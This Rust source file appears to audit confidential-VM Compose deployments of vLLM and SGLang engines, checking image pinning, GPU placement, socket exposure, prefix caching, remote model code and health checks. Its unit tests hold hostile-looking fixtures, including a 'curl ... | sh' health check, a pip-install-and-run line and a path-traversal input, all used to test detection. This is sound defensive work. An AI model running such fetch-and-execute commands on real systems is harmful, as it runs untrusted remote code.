    matches!(host, "localhost" | "::1" | "0.0.0.0") || host.starts_with("127.")
}

/// A `&` that sends a command to the background, not `&&` or a redirection like `2>&1`.
fn backgrounds(line: &str) -> bool {
    let bytes = line.as_bytes();
    (0..bytes.len()).any(|i| {
        let (before, after) = (
            i.checked_sub(1).map(|j| bytes[j]),
            bytes.get(i + 1).copied(),
        );
        bytes[i] == b'&'
            && !matches!(before, Some(b'&' | b'>' | b'<'))
            && !matches!(after, Some(b'&' | b'>'))
    })
}

/// What a health check does beyond probing local state, if anything.
fn health_finding(line: &str) -> Option<String> {
    let remote = line.split("://").skip(1).find_map(|rest| {
        let host = rest
            .split(|c: char| "/?#'\" )".contains(c))
            .next()
            .unwrap_or(rest);
        let host = host.rsplit_once(':').map_or(host, |(h, port)| {
            if port.bytes().all(|b| b.is_ascii_digit()) {
                h
            } else {
                host
            }
        });
        (!loopback(host)).then(|| format!("reaches {host}"))
    });
    let piped = line.split('|').skip(1).any(|rest| {
        let program = rest.split_whitespace().next().unwrap_or("");
        matches!(
            program.rsplit('/').next(),
            Some("sh" | "bash" | "python" | "python3")
        )
    });
    remote
        .or_else(|| backgrounds(line).then(|| "leaves a process running".to_owned()))
        .or_else(|| {
            (piped || INSTALLS.iter().any(|i| line.contains(i)))
                .then(|| "installs or runs fetched code".to_owned())
        })
}

fn health_check(definitions: &BTreeMap<String, Value>) -> Check {
    let tests: Vec<(&str, String)> = definitions
        .iter()
        .filter_map(|(n, v)| health_test(v).map(|t| (n.as_str(), t)))
        .collect();
    let findings: Vec<(&str, String)> = tests
        .iter()
        .filter_map(|(n, t)| health_finding(t).map(|f| (*n, f)))
        .collect();
    if findings.is_empty() {
        let detail = match tests.len() {
            0 => "no running service has a health check".to_owned(),
            n => format!("{n} health checks probe only local state"),
        };
        return Check::new(4, HEALTH, Status::Pass, detail);
    }
    let detail = format!(
        "health checks beyond local probes: {}",
        findings
            .iter()
            .map(|(n, f)| format!("{} {f}", listed(&[n], definitions)))
            .collect::<Vec<_>>()
            .join("; ")
    );
    let names = findings.into_iter().map(|(n, _)| n.to_owned()).collect();
    Check::new(4, HEALTH, Status::Warn, detail).about(names)
}

/// Each word of a service's entrypoint and command, a shell line split on whitespace.
fn arguments(value: &Value) -> Vec<&str> {
    ["entrypoint", "command"]
        .into_iter()
        .filter_map(|key| value.get(key))
        .flat_map(|v| match v {
            Value::String(line) => line.split_whitespace().collect(),
            Value::Sequence(words) => words
                .iter()
                .filter_map(Value::as_str)
                .flat_map(str::split_whitespace)
                .collect(),
            _ => Vec::new(),
        })
        .collect()
}

/// The value given to a flag, as `--flag value` or `--flag=value`.
fn flag_value<'a>(args: &[&'a str], flag: &str) -> Option<&'a str> {
    args.iter()
        .enumerate()
        .find_map(|(i, arg)| match arg.strip_prefix(flag) {
            Some("") => args.get(i + 1).copied(),
            Some(rest) => rest.strip_prefix('='),
            None => None,
        })
}

fn has_flag(args: &[&str], flag: &str) -> bool {
    args.iter().any(|arg| {
        arg.strip_prefix(flag)
            .is_some_and(|rest| rest.is_empty() || rest.starts_with('='))
    })
}

#[derive(Clone, Copy, PartialEq)]
enum Engine {
    Vllm,
    Sglang,
}

fn engine(value: &Value, args: &[&str]) -> Option<Engine> {
    let named = |word: &str| {
        image_of(value).is_some_and(|i| i.contains(word)) || args.iter().any(|a| a.contains(word))
    };
    if named("sglang") {
        Some(Engine::Sglang)
    } else if named("vllm") {
        Some(Engine::Vllm)
    } else {
        None
    }
}

/// What a flaw in one service could reach beyond it: an engine on a model's path that leaves on the
/// prefix cache its callers share (vLLM's and SGLang's default), code from the model's repository run by
/// `--trust-remote-code`, weights in PyTorch's bin format, vLLM's development or profiler endpoints.
fn reach_findings(name: &str, value: &Value, engines: &[&str]) -> Vec<&'static str> {
    let args = arguments(value);
    let off = match engines
        .contains(&name)
        .then(|| engine(value, &args))
        .flatten()
    {
        Some(Engine::Vllm) => has_flag(&args, "--no-enable-prefix-caching"),
        Some(Engine::Sglang) => has_flag(&args, "--disable-radix-cache"),
        None => true,
    };
    let shared = (!off).then_some("does not turn prefix caching off");
    let remote = has_flag(&args, "--trust-remote-code")
        .then_some("runs code from the model's repository (--trust-remote-code)");
    let bin = (flag_value(&args, "--load-format") == Some("pt"))
        .then_some("loads weights in PyTorch's bin format (--load-format pt)");
    let development = (variable(value, "VLLM_SERVER_DEV_MODE").as_deref() == Some("1"))
        .then_some("opens vLLM's development endpoints (VLLM_SERVER_DEV_MODE=1)");
    let profiler = has_flag(&args, "--profiler-config")
        .then_some("opens profiler endpoints (--profiler-config)");
    [shared, remote, bin, development, profiler]
        .into_iter()
        .flatten()
        .collect()
}

fn reach_check(definitions: &BTreeMap<String, Value>, engines: &[&str]) -> Check {
    let findings: Vec<(&str, Vec<&str>)> = definitions
        .iter()
        .map(|(n, v)| (n.as_str(), reach_findings(n, v, engines)))
        .filter(|(_, found)| !found.is_empty())
        .collect();
    if findings.is_empty() {
        let detail = format!(
            "{} running services: no shared prefix cache, remote model code, bin weights or development endpoints",
            definitions.len()
        );
        return Check::new(4, REACH, Status::Pass, detail);
    }
    let detail = format!(
        "what a flaw could reach: {}",
        findings
            .iter()
            .map(|(n, found)| format!("{} {}", listed(&[n], definitions), found.join(", ")))
            .collect::<Vec<_>>()
            .join("; ")
    );
    let names = findings.into_iter().map(|(n, _)| n.to_owned()).collect();
    Check::new(4, REACH, Status::Warn, detail).about(names)
}

/// Link 4, the running deployment files themselves: every image pinned by digest,
/// GPUs only on a model's path or for the metrics exporter, what a flaw could reach, each engine's weights, tokenizer and
/// template pinned, no Docker socket and the dstack socket for the proxy only, health checks that
/// probe only local state, each service started from a commit on the default branch (by a release
/// tag or a commit when GitHub gave no answer). Each warns, naming the services; none fails.
pub fn file_checks(
    actions: Option<&[serde_json::Value]>,
    files: &[File],
    profile: Option<&Profile>,
) -> [Check; 7] {
    let unknown =
        |detail: String| FILE_CHECKS.map(|id| Check::new(4, id, Status::Unknown, detail.clone()));
    let Some(actions) = actions else {
        return unknown("no launcher log".into());
    };
    let Some(profile) = profile else {
        return unknown("no deployment files".into());
    };
    let definitions = match definitions(actions, &mut Copies::new(files)) {
        Ok(d) => d,
        Err(e) => return unknown(format!("{e:#}")),
    };
    let rules = profile::rules();
    let on_path: BTreeSet<&str> = profile
        .models
        .iter()
        .flat_map(|m| m.path.services.iter().map(String::as_str))
        .collect();
    let image_is = |name: &str, repository: &str| {
        image_of(&definitions[name]).is_some_and(|i| profile::repository(i) == repository)
    };
    let tagged: Vec<&str> = definitions
        .iter()
        .filter(|(_, v)| !digest_pinned(image_of(v)))
        .map(|(n, _)| n.as_str())
        .collect();
    let with_gpus: Vec<&str> = definitions
        .iter()
        .filter(|(_, v)| uses_gpus(v))
        .map(|(n, _)| n.as_str())
        .collect();
    let (engines, outside): (Vec<&str>, Vec<&str>) = with_gpus
        .iter()
        .copied()
        .filter(|n| !image_is(n, &rules.proxy) && !rules.metrics.iter().any(|m| image_is(n, m)))
        .partition(|n| on_path.contains(n));
    let (docker, agent) = socket_holders(&definitions, |n| image_is(n, &rules.proxy));
    let loose: Vec<(&str, Vec<&str>)> = engines
        .iter()
        .map(|n| (*n, unpinned(&definitions[*n])))
        .filter(|(_, parts)| !parts.is_empty())
        .collect();
    let weights = match (engines.len(), loose.is_empty()) {
        (0, _) => Check::new(
            4,
            WEIGHTS,
            Status::Unknown,
            "no engine with GPUs on a model's path",
        ),
        (n, true) => Check::new(
            4,
            WEIGHTS,
            Status::Pass,
            format!("{n} engines load weights, tokenizer and template pinned"),
        ),
        (_, false) => {
            let named = loose
                .iter()
                .map(|(n, parts)| format!("{} {}", listed(&[n], &definitions), parts.join(", ")))
                .collect::<Vec<_>>()
                .join("; ");
            Check::new(4, WEIGHTS, Status::Warn, format!("not pinned: {named}"))
                .about(loose.iter().map(|(n, _)| (*n).to_owned()).collect())
        }
    };
    [
        warned(
            IMAGES,
            format!(
                "{} running services, each image pinned by digest",
                definitions.len()
            ),
            "images not pinned by digest",
            tagged,
            &definitions,
        ),
        warned(
            GPUS,
            format!(
                "{} services use GPUs, each on a model's path or the metrics exporter",
                with_gpus.len()
            ),
            "GPUs outside a model's path",
            outside,
            &definitions,
        ),
        reach_check(&definitions, &engines),
        weights,
        sockets_check(docker, agent, &definitions),
        health_check(&definitions),
        source_check(actions, files),
    ]
}

/// An image with its digest cut to 12 characters.
fn short_image(image: &str) -> String {
    match image.split_once("@sha256:") {
        Some((name, digest)) => format!("{}@sha256:{}", hub(name), &digest[..digest.len().min(12)]),
        None => hub(image).to_owned(),
    }
}

/// The compose-manager image the measured compose pins: its service's image, or the default of the
/// `${VAR:-default}` it reads.
fn pinned_manager(app_compose: &str) -> Option<String> {
    let yaml = serde_json::from_str::<serde_json::Value>(app_compose)
        .ok()?
        .get("docker_compose_file")?
        .as_str()?
        .to_owned();
    let services = services(&yaml).ok()?;
    defaulted(image_of(services.get(launcher::MANAGER)?)?).map(str::to_owned)
}

/// An image as the compose pins it: itself, or the default of the `${VAR:-default}` it reads.
fn defaulted(image: &str) -> Option<&str> {
    match image.strip_prefix("${") {
        Some(rest) => rest.split_once(":-")?.1.strip_suffix('}'),
        None => Some(image),
    }
}

/// A passing `launcher_log_bound` warns, naming both images, when the compose-manager
/// the log last started is not the image the measured compose pins.
pub fn manager_pinned(check: Check, report: &Report) -> Check {
    if check.status != Status::Pass {
        return check;
    }
    let started = report.compose_manager_attestation.as_ref().and_then(|m| {
        m.actions
            .iter()
            .rev()
            .find(|a| {
                a.get("action").and_then(serde_json::Value::as_str)
                    == Some("compose_manager_started")
            })
            .and_then(|a| a.get("image")?.as_str())
    });
    let Some(started) = started else {
        let detail = format!(
            "{}; no compose-manager start left in the log to compare",
            check.detail
        );
        return Check::new(check.link, check.id, Status::Pass, detail);
    };
    let pinned = pinned_manager(&report.info.tcb_info.app_compose);
    if pinned.as_deref() == Some(started) {
        let detail = format!(
            "{}; compose-manager is the measured compose's pin",
            check.detail
        );
        return Check::new(check.link, check.id, Status::Pass, detail);
    }
    let detail = format!(
        "{}; the log started compose-manager {}, the measured compose pins {}",
        check.detail,
        short_image(started),
        pinned
            .as_deref()
            .map_or_else(|| "none".to_owned(), short_image)
    );
    Check::new(check.link, check.id, Status::Warn, detail).about(vec![launcher::MANAGER.to_owned()])
}

/// The check when the quote, and so the launcher log, could not be verified.
pub fn unverified() -> Check {
    Check::new(4, ID, Status::Unknown, "quote not verified")
}

#[cfg(test)]
mod tests {
    use super::*;

    const PACK: &str = r#"
x-proxy: &proxy
  image: nearaidev/proxy@sha256:aa
  privileged: true
  volumes:
    - /var/run/dstack.sock:/var/run/dstack.sock
    - certs:/etc/certs:ro

services:
  proxy-a:
    <<: *proxy
  model-a:
    image: docker.io/nearaidev/engine@sha256:bb
    volumes:
      - cache:/root/.cache
  logs:
    image: vendor/collector@sha256:cc
    volumes:
      - /var/lib/docker/containers:/logs:ro
  relay:
    image: nginx@sha256:dd
    volumes:
      - /var/run/dstack.sock:/var/run/dstack.sock
      - /var/run/relay:/sock
  app:
    image: vendor/app@sha256:ee
    volumes:
      - type: bind
        source: /var/run/relay/dstack.sock
        target: /var/run/dstack.sock
"#;

    fn sha(content: &str) -> String {
        hex::encode(Sha256::digest(content.as_bytes()))
    }

    fn up(content: &str, services: &[&str]) -> serde_json::Value {
        serde_json::json!({
            "action": "compose_up",
            "file": "prod/pack.yaml",
            "file_sha256": sha(content),
            "commit": "c".repeat(40),
            "tag": "v0.0.1",
            "services": services,
        })
    }

    fn copy_of(content: &str) -> File {
        File {
            file: "prod/pack.yaml".into(),
            commit: "c".repeat(40),
            sha256: sha(content),
            content: Some(content.to_owned()),
            error: None,
            merged: None,
        }
    }

    fn deployed(content: &str, services: &[&str]) -> (Vec<serde_json::Value>, Vec<File>) {
        (vec![up(content, services)], vec![copy_of(content)])
    }

    fn appraise(actions: Option<&[serde_json::Value]>, files: &[File]) -> (Status, String) {
        let found = check(actions, files);
        (found.status, found.detail)
    }

    fn appraised(content: &str, services: &[&str]) -> (Status, String) {
        let (actions, files) = deployed(content, services);
        appraise(Some(&actions), &files)
    }

    #[test]
    fn a_relayed_socket_names_the_service_behind_it_and_the_relay() {
        let (status, detail) = appraised(PACK, &[]);
        assert_eq!(status, Status::Warn);
        assert_eq!(
            detail,
            "images outside nearaidev/ and nearai/ can ask for a quote: \
             app (vendor/app) through relay; relay (nginx)"
        );
        let (actions, files) = deployed(PACK, &[]);
        assert_eq!(check(Some(&actions), &files).services, ["app", "relay"]);
    }

    #[test]
    fn only_the_provider_reaching_the_socket_passes() {
        let (status, detail) = appraised(PACK, &["proxy-a", "model-a", "logs"]);
        assert_eq!(status, Status::Pass, "{detail}");
        assert!(detail.starts_with("3 running services"));
    }

    #[test]
    fn a_service_not_started_is_not_counted() {
        let (status, _) = appraised(PACK, &["proxy-a", "app"]);
        assert_eq!(status, Status::Pass);
    }

    #[test]
    fn a_parent_directory_privilege_or_shared_volumes_reach_the_quote() {
        let yaml = r#"
services:
  run:
    image: vendor/run
    volumes: ["/run:/host-run"]
  device:
    image: vendor/device
    devices: ["/dev/tdx_guest:/dev/tdx_guest"]
  root:
    image: vendor/root
    privileged: true
  sidecar:
    image: vendor/sidecar
    volumes_from: ["service:run:ro"]
"#;
        let (status, detail) = appraised(yaml, &[]);
        assert_eq!(status, Status::Warn);
        assert!(
            detail.ends_with(
                "device (vendor/device); root (vendor/root), privileged; run (vendor/run); \
                 sidecar (vendor/sidecar) through run"
            ),
            "{detail}"
        );
    }

    #[test]
    fn a_missing_or_altered_copy_or_service_is_unknown() {
        let (actions, mut files) = deployed(PACK, &["proxy-a"]);
        assert_eq!(appraise(None, &files).0, Status::Unknown);
        let missing = appraise(Some(&actions), &[]);
        assert_eq!(missing.0, Status::Unknown);
        assert!(missing.1.starts_with("no copy of prod/pack.yaml"));
        files[0].content = Some(PACK.replace("vendor/app", "vendor/other"));
        assert_eq!(appraise(Some(&actions), &files).0, Status::Unknown);
        let (actions, files) = deployed(PACK, &["absent"]);
        assert_eq!(
            appraise(Some(&actions), &files),
            (Status::Unknown, "absent is not in prod/pack.yaml".into())
        );
    }

    #[test]
    fn services_stopped_by_name_after_their_whole_file_started_are_gone() {
        let down = serde_json::json!({"action": "compose_down", "file": "prod/pack.yaml", "services": ["app", "relay"]});
        let actions = [up(PACK, &[]), down];
        let (status, detail) = appraise(Some(&actions), &[copy_of(PACK)]);
        assert_eq!(status, Status::Pass, "{detail}");
        assert!(detail.starts_with("3 running services"));
    }

    #[test]
    fn a_whole_file_without_a_copy_matters_only_while_it_runs() {
        let old = PACK.replace("vendor/app", "vendor/old");
        let replaced = [up(&old, &[]), up(PACK, &["proxy-a"])];
        assert_eq!(
            appraise(Some(&replaced), &[copy_of(PACK)]).0,
            Status::Unknown
        );
        let stopped = [
            up(&old, &[]),
            serde_json::json!({"action": "compose_down", "file": "prod/pack.yaml"}),
            up(PACK, &["proxy-a"]),
        ];
        assert_eq!(appraise(Some(&stopped), &[copy_of(PACK)]).0, Status::Pass);
    }

    fn files_reviewed(content: &str) -> [Check; 7] {
        let (actions, files) = deployed(content, &[]);
        let profile = profile::derive(&launcher::workload(&actions), &files);
        file_checks(Some(&actions), &files, Some(&profile))
    }

    fn deployment(engine_b: &str) -> String {
        let (a, b, c) = ("a".repeat(64), "b".repeat(64), "c".repeat(40));
        format!(
            r#"
services:
  proxy-a:
    image: nearaidev/vllm-proxy-rs@sha256:{a}
    runtime: nvidia
    volumes:
      - /var/run/dstack.sock:/var/run/dstack.sock
    environment:
      - NVIDIA_VISIBLE_DEVICES=all
      - MODEL_NAME=vendor/model-a
      - VLLM_BACKEND_URLS=http://engine-a:8000
  engine-a:
    image: nearaidev/vllm@sha256:{b}
    runtime: nvidia
    command: vendor/model-a --revision {c} --port 8000 --no-enable-prefix-caching
    healthcheck:
      test: ["CMD-SHELL", "curl -sf http://127.0.0.1:8000/health 2>&1 >/dev/null || exit 1"]
  proxy-b:
    image: nearaidev/vllm-proxy-rs@sha256:{a}
    environment:
      MODEL_NAME: vendor/model-b
      VLLM_BASE_URL: http://engine-b:8000
  engine-b:
{engine_b}
  dcgm:
    image: nvcr.io/nvidia/k8s/dcgm-exporter@sha256:{b}
    runtime: nvidia
  quiet:
    image: vendor/cpu@sha256:{b}
    runtime: nvidia
    environment:
      NVIDIA_VISIBLE_DEVICES: none
"#
        )
    }

    #[test]
    fn pinned_files_with_gpus_only_on_model_paths_pass() {
        let engine_b = format!(
            "    image: nearaidev/sglang@sha256:{}\n    deploy:\n      resources:\n        \
             reservations:\n          devices:\n            - driver: nvidia\n              \
             capabilities: [gpu]\n    command: sglang serve --disable-radix-cache --model-path \
             /root/.cache/huggingface/hub/models--vendor--model-b/snapshots/{}\n",
            "d".repeat(64),
            "e".repeat(40)
        );
        let [images, gpus, reach, weights, sockets, health, source] =
            files_reviewed(&deployment(&engine_b));
        assert_eq!(sockets.status, Status::Pass, "{}", sockets.detail);
        assert_eq!(
            (reach.status, reach.detail.as_str()),
            (
                Status::Pass,
                "6 running services: no shared prefix cache, remote model code, bin weights or \
                 development endpoints"
            )
        );
        assert_eq!(
            (health.status, health.detail.as_str()),
            (Status::Pass, "1 health checks probe only local state")
        );
        assert_eq!(images.status, Status::Pass, "{}", images.detail);
        assert_eq!(
            images.detail,
            "6 running services, each image pinned by digest"
        );
        assert_eq!(gpus.status, Status::Pass, "{}", gpus.detail);
        assert_eq!(
            gpus.detail,
            "4 services use GPUs, each on a model's path or the metrics exporter"
        );
        assert_eq!(weights.status, Status::Pass, "{}", weights.detail);
        assert_eq!(
            weights.detail,
            "2 engines load weights, tokenizer and template pinned"
        );
        assert_eq!(source.status, Status::Pass, "{}", source.detail);
        assert!(
            source
                .detail
                .starts_with("1 running services, each started by a release tag")
        );
    }

    #[test]
    fn shared_caches_remote_code_bin_weights_and_development_endpoints_warn_and_are_named() {
        let engine_b = format!(
            "    image: nearaidev/sglang@sha256:{}\n    gpus: all\n    command: sglang serve \
             --model-path /root/.cache/huggingface/hub/models--vendor--model-b/snapshots/{} \
             --trust-remote-code --load-format=pt\n  tool:\n    image: vendor/tool@sha256:{}\n    \
             command: [\"python\", \"-m\", \"vllm.entrypoints.openai.api_server\", \
             \"--profiler-config\", \"p.json\"]\n    environment:\n      VLLM_SERVER_DEV_MODE: \"1\"\n",
            "d".repeat(64),
            "e".repeat(40),
            "f".repeat(64)
        );
        let [_, _, reach, ..] = files_reviewed(&deployment(&engine_b));
        assert_eq!(
            (reach.status, reach.detail.as_str()),
            (
                Status::Warn,
                "what a flaw could reach: engine-b (nearaidev/sglang) does not turn prefix caching \
                 off, runs code from the model's repository (--trust-remote-code), loads weights in \
                 PyTorch's bin format (--load-format pt); tool (vendor/tool) opens vLLM's \
                 development endpoints (VLLM_SERVER_DEV_MODE=1), opens profiler endpoints \
                 (--profiler-config)"
            )
        );
        assert_eq!(reach.services, ["engine-b", "tool"]);
        let default_vllm = deployment("    image: vendor/cpu@sha256:0\n")
            .replace(" --no-enable-prefix-caching", "");
        let [_, _, reach, ..] = files_reviewed(&default_vllm);
        assert_eq!(
            reach.detail,
            "what a flaw could reach: engine-a (nearaidev/vllm) does not turn prefix caching off"
        );
    }

    #[test]
    fn a_tag_a_variable_model_and_a_gpu_outside_a_path_warn_and_are_named() {
        let engine_b = format!(
            "    image: nearaidev/sglang:v1\n    gpus: all\n    command: sglang serve \
             --model-path ${{MODEL}} --revision {}\n  tool:\n    image: vendor/tool@sha256:{}\n    \
             devices: [\"/dev/nvidia0:/dev/nvidia0\"]\n",
            "e".repeat(40),
            "f".repeat(64)
        );
        let [images, gpus, _, weights, ..] = files_reviewed(&deployment(&engine_b));
        assert_eq!(
            (images.status, images.detail.as_str()),
            (
                Status::Warn,
                "images not pinned by digest: engine-b (nearaidev/sglang:v1)"
            )
        );
        assert_eq!(images.services, ["engine-b"]);
        assert_eq!(
            (gpus.status, gpus.detail.as_str()),
            (
                Status::Warn,
                "GPUs outside a model's path: tool (vendor/tool)"
            )
        );
        assert_eq!(
            (weights.status, weights.detail.as_str()),
            (
                Status::Warn,
                "not pinned: engine-b (nearaidev/sglang:v1) weights"
            )
        );
        assert_eq!(weights.services, ["engine-b"]);
    }

    #[test]
    fn a_model_named_without_a_revision_is_not_pinned() {
        let by_name = serde_yaml::from_str("command: vendor/model-a --port 8000").unwrap();
        let short = serde_yaml::from_str("command: vendor/model-a --revision main").unwrap();
        let pinned = serde_yaml::from_str(&format!(
            "command: [\"--model\", \"vendor/model-a\", \"--revision={}\"]",
            "a".repeat(40)
        ))
        .unwrap();
        assert_eq!(unpinned(&by_name), ["weights"]);
        assert_eq!(unpinned(&short), ["weights"]);
        assert!(unpinned(&pinned).is_empty());
    }

    #[test]
    fn a_tokenizer_and_template_are_pinned_by_a_snapshot_the_compose_or_a_digest() {
        let (c, d) = ("c".repeat(40), "d".repeat(64));
        let engine = |image: &str, flags: &str| -> Value {
            serde_yaml::from_str(&format!(
                "image: {image}\ncommand: vendor/model --revision {c} {flags}"
            ))
            .unwrap()
        };
        let digest = format!("vendor/vllm@sha256:{d}");
        let snapshot = format!("/hf/models--vendor--model/snapshots/{c}");
        let cases = [
            (digest.as_str(), String::new(), vec![]),
            (
                digest.as_str(),
                format!("--chat-template {snapshot}/t.jinja"),
                vec![],
            ),
            (
                digest.as_str(),
                "--chat-template /app/t.jinja".into(),
                vec![],
            ),
            (
                "vendor/vllm:v1",
                "--chat-template /app/t.jinja".into(),
                vec!["template"],
            ),
            (
                digest.as_str(),
                "--chat-template https://example.com/t.jinja".into(),
                vec!["template"],
            ),
            (
                digest.as_str(),
                "--chat-template ${TEMPLATE}".into(),
                vec!["template"],
            ),
            (
                digest.as_str(),
                "--chat-template '{% for m in messages %}'".into(),
                vec![],
            ),
            (
                digest.as_str(),
                "--tokenizer vendor/tok".into(),
                vec!["tokenizer"],
            ),
            (
                digest.as_str(),
                format!("--tokenizer vendor/tok --tokenizer-revision {c}"),
                vec![],
            ),
            (digest.as_str(), format!("--tokenizer {snapshot}"), vec![]),
        ];
        for (image, flags, expected) in cases {
            assert_eq!(
                unpinned(&engine(image, &flags)),
                expected,
                "{image} {flags}"
            );
        }
        let mounted: Value = serde_yaml::from_str(&format!(
            "image: {digest}\nvolumes: [\"/srv/t:/app\"]\ncommand: vendor/model --revision {c} \
             --chat-template /app/t.jinja"
        ))
        .unwrap();
        assert_eq!(unpinned(&mounted), ["template"]);
        let template_only: Value = serde_yaml::from_str(&format!(
            "image: {digest}\ncommand: --model-path vendor/model --chat-template {snapshot}/t.jinja"
        ))
        .unwrap();
        assert_eq!(unpinned(&template_only), ["weights"]);
    }

    #[test]
    fn a_whole_file_deploy_replaces_its_files_earlier_services_where_the_checks_replay() {
        let old = "services:\n  a: {image: x}\n  b: {image: y}\n";
        let new = "services:\n  a: {image: z}\n";
        let actions = [up(old, &["a", "b"]), up(new, &[])];
        let files = [copy_of(new)];
        let found = definitions(&actions, &mut Copies::new(&files)).unwrap();
        let images: Vec<(&str, Option<&str>)> = found
            .iter()
            .map(|(name, v)| (name.as_str(), v.get("image").and_then(Value::as_str)))
            .collect();
        assert_eq!(images, [("a", Some("z"))]);
    }

    #[test]
    fn a_service_started_by_another_tag_or_none_warns_and_is_named() {
        let started = |tag: Option<&str>, service: &str| {
            let mut action = up("services: {}", &[service]);
            action["tag"] = tag.map_or(serde_json::Value::Null, Into::into);
            action
        };
        let commit = "e".repeat(40);
        let actions = [
            started(Some("v0.0.443"), "cleanup"),
            started(Some(&commit), "engine"),
            started(Some("gpu03-trial"), "router"),
            started(None, "proxy"),
        ];
        let check = source_check(&actions, &[]);
        assert_eq!(
            (check.status, check.detail.as_str()),
            (
                Status::Warn,
                "started by another tag or none: proxy (no tag), router (tag gpu03-trial)"
            )
        );
        assert_eq!(check.services, ["proxy", "router"]);
        assert_eq!(source_check(&actions[..2], &[]).status, Status::Pass);
    }

    #[test]
    fn a_commit_github_puts_off_the_default_branch_warns_and_one_on_it_passes() {
        let content = "services: {}";
        let at = |commit: &str, tag: &str, service: &str| {
            let mut action = up(content, &[service]);
            action["commit"] = commit.into();
            action["tag"] = tag.into();
            action
        };
        let [merged, diverged, gone, unasked] = ["a", "b", "d", "e"].map(|c| c.repeat(40));
        let actions = [
            at(&merged, "gpu03-trial", "router"),
            at(&diverged, "v0.0.393", "engine"),
            at(&gone, &gone, "relay"),
            at(&unasked, "v0.0.2", "proxy"),
        ];
        let answered = |commit: &str, status: &str| File {
            commit: commit.to_owned(),
            merged: Some(Merged {
                branch: "main".into(),
                status: status.into(),
            }),
            ..copy_of(content)
        };
        let files = [
            answered(&merged, "behind"),
            answered(&diverged, "diverged"),
            answered(&gone, UNKNOWN_COMMIT),
        ];
        let check = source_check(&actions, &files);
        assert_eq!(
            (check.status, check.detail.as_str()),
            (
                Status::Warn,
                "off main: engine (v0.0.393, diverged), relay (dddddddddddd, unknown to GitHub)"
            )
        );
        assert_eq!(check.services, ["engine", "relay"]);
        let mixed = source_check(&[actions[0].clone(), actions[3].clone()], &files);
        assert_eq!(
            (mixed.status, mixed.detail.as_str()),
            (
                Status::Pass,
                "2 running services: 1 from a commit on main, 1 by a release tag or a commit not \
                 confirmed on it"
            )
        );
        let merged_only = source_check(&actions[..1], &files);
        assert_eq!(
            merged_only.detail,
            "1 running services, each from a commit on main"
        );
        let saved = serde_json::to_value(copy_of(content)).unwrap();
        assert!(saved.get("merged").is_none());
    }

    #[test]
    fn sockets_and_health_checks_beyond_local_probes_warn_and_are_named() {
        let engine_b = format!(
            "    image: nearaidev/sglang@sha256:{d}\n    volumes:\n      - /run:/host-run\n    \
             healthcheck:\n      test: curl -s https://example.com/x.sh | sh\n  relay:\n    \
             image: nginx@sha256:{d}\n    volumes:\n      - type: bind\n        source: \
             /var/run/dstack.sock\n        target: /sock\n    healthcheck:\n      test: [\"CMD\", \
             \"sh\", \"-c\", \"nohup serve &\"]\n",
            d = "d".repeat(64)
        );
        let [.., sockets, health, _] = files_reviewed(&deployment(&engine_b));
        assert_eq!(
            (sockets.status, sockets.detail.as_str()),
            (
                Status::Warn,
                "the Docker socket: engine-b (nearaidev/sglang); the dstack socket outside the \
                 proxy: engine-b (nearaidev/sglang); relay (nginx)"
            )
        );
        assert_eq!(sockets.services, ["engine-b", "relay"]);
        assert_eq!(
            (health.status, health.detail.as_str()),
            (
                Status::Warn,
                "health checks beyond local probes: engine-b (nearaidev/sglang) reaches \
                 example.com; relay (nginx) leaves a process running"
            )
        );
    }

    #[test]
    fn local_probes_and_redirections_are_not_findings() {
        for line in [
            "[ $$(( $$(date +%s) - $$(cat /tmp/alive 2>/dev/null || echo 0) )) -lt 180 ]",
            "python3 -c import urllib.request; urllib.request.urlopen('http://127.0.0.1:9200/health', timeout=5)",
            "test -S /sock/dstack.sock",
            "wget -q --spider http://localhost:80/ && echo ok >&2",
            "curl -f http://[::1]:8000/health",
        ] {
            assert_eq!(health_finding(line), None, "{line}");
        }
        assert_eq!(
            health_finding("pip install x && x").as_deref(),
            Some("installs or runs fetched code")
        );
        assert_eq!(
            health_finding("curl http://engine:8080/ok").as_deref(),
            Some("reaches engine")
        );
    }

    #[test]
    fn without_a_log_or_deployment_files_the_file_checks_are_unknown() {
        let (actions, files) = deployed(PACK, &[]);
        let none = file_checks(None, &files, None);
        assert!(none.iter().all(|c| c.status == Status::Unknown));
        let unread = file_checks(Some(&actions), &files, None);
        assert_eq!(unread[0].detail, "no deployment files");
        let profile = profile::derive(&launcher::workload(&actions), &[]);
        let missing = file_checks(Some(&actions), &[], Some(&profile));
        assert!(missing[1].detail.starts_with("no copy of prod/pack.yaml"));
    }

    #[test]
    fn the_images_are_the_measured_compose_and_the_running_services() {
        let yaml = "services:\n  compose-manager:\n    \
                    image: ${MANAGER:-nearaidev/compose-manager@sha256:aa}\n";
        let app_compose = serde_json::json!({ "docker_compose_file": yaml }).to_string();
        let (actions, files) = deployed(PACK, &["model-a", "relay"]);
        let (both, unread) = images(&app_compose, Some(&actions), &files);
        assert_eq!(unread, None);
        assert_eq!(
            Vec::from_iter(both),
            [
                "docker.io/nearaidev/engine@sha256:bb",
                "nearaidev/compose-manager@sha256:aa",
                "nginx@sha256:dd"
            ]
        );
        let (measured, unread) = images(&app_compose, Some(&actions), &[]);
        assert_eq!(measured.len(), 1);
        assert!(unread.unwrap().starts_with("no copy of prod/pack.yaml"));
        let (gateway, unread) = images(&app_compose, None, &[]);
        assert_eq!((gateway.len(), unread), (1, None));
    }

    #[test]
    fn the_repository_is_the_one_the_measured_compose_names() {
        let yaml = "services:\n  compose-manager:\n    image: nearaidev/compose-manager@sha256:aa\n    \
                    environment:\n      - GITHUB_REPO=https://github.com/nearai/cvm-compose-files\n      \
                    - WORK_DIR=/app/work\n";
        let app_compose = serde_json::json!({ "docker_compose_file": yaml }).to_string();
        let near = repository(&app_compose).unwrap();
        assert_eq!(
            url(&near, &"7b".repeat(20), "prod/pack.yaml").unwrap(),
            format!(
                "https://raw.githubusercontent.com/nearai/cvm-compose-files/{}/prod/pack.yaml",
                "7b".repeat(20)
            )
        );
        assert!(url(&near, &"7b".repeat(20), "prod/../secret").is_err());
        assert!(url(&near, "main", "prod/pack.yaml").is_err());
        let two = format!(
            "{yaml}  other:\n    image: x\n    environment:\n      GITHUB_REPO: https://github.com/other/repo\n"
        );
        let app_compose = serde_json::json!({ "docker_compose_file": two }).to_string();
        assert!(repository(&app_compose).is_err());
    }
}
